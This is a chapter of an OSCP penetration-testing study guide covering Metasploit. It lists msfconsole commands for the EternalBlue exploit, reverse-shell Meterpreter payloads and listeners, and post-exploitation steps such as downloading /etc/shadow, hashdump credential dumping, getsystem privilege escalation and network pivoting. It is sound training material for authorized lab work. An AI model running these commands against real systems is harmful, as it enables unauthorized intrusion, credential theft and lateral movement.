# 16 — Metasploit Framework

[← Back to index](README.md)

> ℹ️ **OSCP allows Metasploit on ONLY ONE machine in the exam.** Use it strategically — save
> it for the machine where you need it most (usually the hardest standalone or as a backup).
> You must be able to exploit everything else without Metasploit.

## 16.1 Essential msfconsole Commands

```text
# Search for modules
search type:exploit name:apache
search cve:2021 type:exploit platform:linux
search eternalblue

# Use and configure a module
use exploit/windows/smb/ms17_010_eternalblue
options
set RHOSTS TARGET_IP
set LHOST tun0
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
run

# Multi/handler listener
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp
set LHOST tun0
set LPORT 4444
set ExitOnSession false
run -j

# Manage sessions
sessions
sessions -i 1
sessions -k 1

# Background session
background        # Or Ctrl+Z
```

## 16.2 Meterpreter Post-Exploitation

```text
# System info
sysinfo && getuid && getpid

# File operations
download /etc/shadow
upload /tmp/linpeas.sh /tmp/linpeas.sh
ls && cd /tmp

# Shell
shell
execute -f cmd.exe -i

# Privilege escalation suggestions
run post/multi/recon/local_exploit_suggester
getsystem
run post/windows/manage/migrate

# Credential dumping
hashdump
run post/windows/gather/credentials/credential_collector

# Pivoting
run autoroute -s 10.10.x.0/24
route add 10.10.x.0/24 SESSION_ID
use auxiliary/server/socks_proxy
set SRVPORT 1080
run -j
```

---

[← Prev: 15 — Pivoting & Port Redirection](15-pivoting-and-port-redirection.md) | [Next: 17 — Antivirus Evasion →](17-antivirus-evasion.md)
